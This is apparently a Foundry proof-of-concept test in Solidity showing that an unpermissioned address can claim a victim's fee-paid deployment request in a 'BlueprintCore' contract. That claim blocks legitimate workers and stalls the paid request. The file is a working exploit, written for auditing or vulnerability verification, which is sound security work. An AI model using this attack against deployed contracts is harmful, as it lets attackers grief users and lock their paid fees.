// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B1);
    address constant WORKER1 = address(0x1111);
    address constant WORKER2 = address(0x2222);
    address constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        (bytes32 pidA, bytes32 reqA) = _createRequest(bytes32(uint256(1)));
        (bytes32 pidB, bytes32 reqB) = _createRequest(bytes32(uint256(2)));

        // Before probe: a legitimate worker claims the first fee-paid request.
        vm.prank(WORKER1);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attack: unpermissioned attacker claims the second fee-paid request.
        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(claimed, "attacker claim failed");

        // After probe: a fresh legitimate worker can no longer claim the request.
        vm.prank(WORKER2);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "legit worker still able to claim after attacker");

        // Attacker is now the assigned worker and never submits proof.
        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // Victim cannot submit proof either; the paid request is stalled.
        vm.prank(VICTIM);
        vm.expectRevert("Wrong worker address");
        blueprint.submitProofOfDeployment(pidB, reqB, "proof");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = pid;
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "https://server", address(mockToken)
        );
    }
}
